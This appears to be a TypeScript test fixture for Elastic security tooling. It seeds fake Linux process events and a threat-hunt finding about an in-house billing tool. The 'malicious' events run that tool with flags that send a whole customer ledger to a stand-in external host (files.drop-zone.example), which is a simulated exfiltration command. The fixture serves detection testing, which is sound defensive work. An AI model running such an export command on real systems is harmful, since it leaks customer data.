/*
 * Copyright Elasticsearch B.V. and/or licensed to Elasticsearch B.V. under one
 * or more contributor license agreements. Licensed under the Elastic License
 * 2.0; you may not use this file except in compliance with the Elastic License
 * 2.0.
 */

/**
 * The gap: an in-house tool that no prebuilt rule can know, so "no rule covers it" is the correct
 * answer of the coverage check. `ncat` and other public tools have prebuilt rules.
 */
export const GAP_TOOL = 'acmeledger';
export const GAP_FLAG = '--export-all';
export const GAP_TECHNIQUE = 'T1567';

export interface SeededEvent {
  id: string;
  document: Record<string, unknown>;
}

const processEvent = ({
  id,
  pid,
  at,
  host,
  user,
  name,
  args,
}: {
  id: string;
  pid: number;
  at: number;
  host: string;
  user: string;
  name: string;
  args: readonly string[];
}): SeededEvent => ({
  id,
  document: {
    '@timestamp': new Date(at).toISOString(),
    'event.kind': 'event',
    'event.category': ['process'],
    'event.type': ['start'],
    'event.action': 'exec',
    'host.name': host,
    'host.os.type': 'linux',
    'user.name': user,
    'process.name': name,
    'process.executable': `/opt/acme/bin/${name}`,
    'process.args': [name, ...args],
    'process.command_line': [name, ...args].join(' '),
    'process.pid': pid,
    'process.parent.name': 'bash',
  },
});

/** What Hunt reports about the gap, and the events behind it: malicious ones and benign ones. */
export const j5Seed = (spaceId: string, eventsIndex: string, now: number = Date.now()) => {
  const title = `The billing tool ${GAP_TOOL} exports the whole customer ledger to an external host`;
  const malicious = [0, 1, 2].map((i) =>
    processEvent({
      id: `${spaceId}-bad-${i}`,
      pid: 4100 + i,
      at: now - (i + 1) * 60_000,
      host: `ledger-db-${i}`,
      user: 'svc_backup',
      name: GAP_TOOL,
      args: [GAP_FLAG, '--dest', 'https://files.drop-zone.example/upload'],
    })
  );
  const benign = [
    { name: GAP_TOOL, args: ['--reconcile', '--date', 'yesterday'] },
    { name: GAP_TOOL, args: ['--export-invoice', '1042'] },
    { name: 'pg_dump', args: ['--schema-only', 'ledger'] },
    { name: 'curl', args: ['-s', 'https://status.acme.internal/health'] },
  ].map(({ name, args }, i) =>
    processEvent({
      id: `${spaceId}-ok-${i}`,
      pid: 4200 + i,
      at: now - (i + 1) * 90_000,
      host: `ledger-db-${i % 3}`,
      user: 'svc_billing',
      name,
      args,
    })
  );
  return {
    malicious,
    benign,
    indicator: {
      title,
      description: `Hunt finding in space ${spaceId}: ${title}.`,
      content: [
        `Hunt found the in-house billing tool ${GAP_TOOL} run with ${GAP_FLAG} and an external`,
        '--dest on database hosts, by a backup service account. This sends the full customer ledger',
        'out of the company. Normal runs reconcile or export one invoice.',
        `The process events are in the index ${eventsIndex}, with the ECS fields process.name,`,
        'process.args, process.command_line, host.name and user.name.',
      ].join(' '),
      technique: GAP_TECHNIQUE,
    },
  };
};
